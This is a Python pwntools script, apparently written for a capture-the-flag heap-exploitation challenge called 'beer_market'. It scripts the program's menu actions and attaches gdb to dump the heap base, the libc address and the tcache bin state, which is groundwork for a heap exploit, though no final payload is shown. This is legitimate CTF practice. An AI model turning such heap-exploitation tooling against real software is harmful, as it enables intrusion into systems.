from pwn import *
import sys,subprocess,time
context.arch='amd64'; context.log_level='error'
import os
HOST,PORT="tcp.tasks.sslctf.ru",11827
def start():
    if len(sys.argv)>1 and sys.argv[1]=="r": return remote(HOST,PORT)
    return process(["./libc/ld-linux-x86-64.so.2","--library-path","./libc","./ex/beer_market"],stderr=subprocess.STDOUT)
def mm(p,o): p.recvuntil(b">"); p.sendline(str(o).encode())
def login(p,u,pw):
    mm(p,1); p.recvuntil(b"Username"); p.sendline(u); p.recvuntil(b"Password"); p.sendline(pw)
def register(p,u,pw):
    mm(p,2); p.recvuntil(b"Username"); p.sendline(u); p.recvuntil(b"Password"); p.sendline(pw)
def acreate(p,name,cost):
    p.recvuntil(b">"); p.sendline(b"1"); p.recvuntil(b"ame"); p.send(name+b"\n")
    p.recvuntil(b"ost"); p.sendline(str(cost).encode())
def alogout(p): p.recvuntil(b">"); p.sendline(b"2")
def buy(p,i): p.recvuntil(b">"); p.sendline(b"1"); p.recvuntil(b">"); p.sendline(str(i).encode())
def drink(p,i): p.recvuntil(b">"); p.sendline(b"2"); p.recvuntil(b">"); p.sendline(str(i).encode())
def inv(p):
    p.recvuntil(b">"); p.sendline(b"3"); return p.recvuntil(b">",drop=True)
def profile(p):
    p.recvuntil(b">"); p.sendline(b"4"); return p.recvuntil(b">",drop=True)
def ulogout(p): p.recvuntil(b">"); p.sendline(b"5")

def gdbdump(pid, extra=""):
    g=r'''
python
import gdb
inf=gdb.selected_inferior()
def rq(a): return int.from_bytes(inf.read_memory(a,8),"little")
maps=open(f"/proc/{inf.pid}/maps").read()
hb=[int(l.split("-")[0],16) for l in maps.splitlines() if "[heap]" in l][0]
libc=[int(l.split("-")[0],16) for l in maps.splitlines() if "libc.so.6" in l and "r-xp" not in l][0]
print("HEAPBASE",hex(hb),"LIBCMAP",hex(libc))
# tcache struct at hb+0x10: counts[64] (2 bytes each) then entries[64] (8 bytes)
# find 0x90 bin index = (0x90-0x20)/0x10 = 7
ent_base=hb+0x10+128  # after 64*2 counts
for idx,sz in [(7,0x90),(5,0x70),(4,0x60),(3,0x50),(2,0x40)]:
    head=rq(ent_base+idx*8)
    cnt=int.from_bytes(inf.read_memory(hb+0x10+idx*2,2),"little")
    if head or cnt: print(f"tcache[{hex(sz)}] count={cnt} head={hex(head)}")
EXTRA
end
detach
quit
'''.replace("EXTRA",extra)
    open("/tmp/g.gdb","w").write(g)
    o=subprocess.run(["gdb","-q","-nx","-p",str(pid),"-x","/tmp/g.gdb"],capture_output=True,text=True,timeout=60)
    return "\n".join(l for l in o.stdout.splitlines() if ("HEAPBASE" in l or "tcache" in l or "DBG" in l))
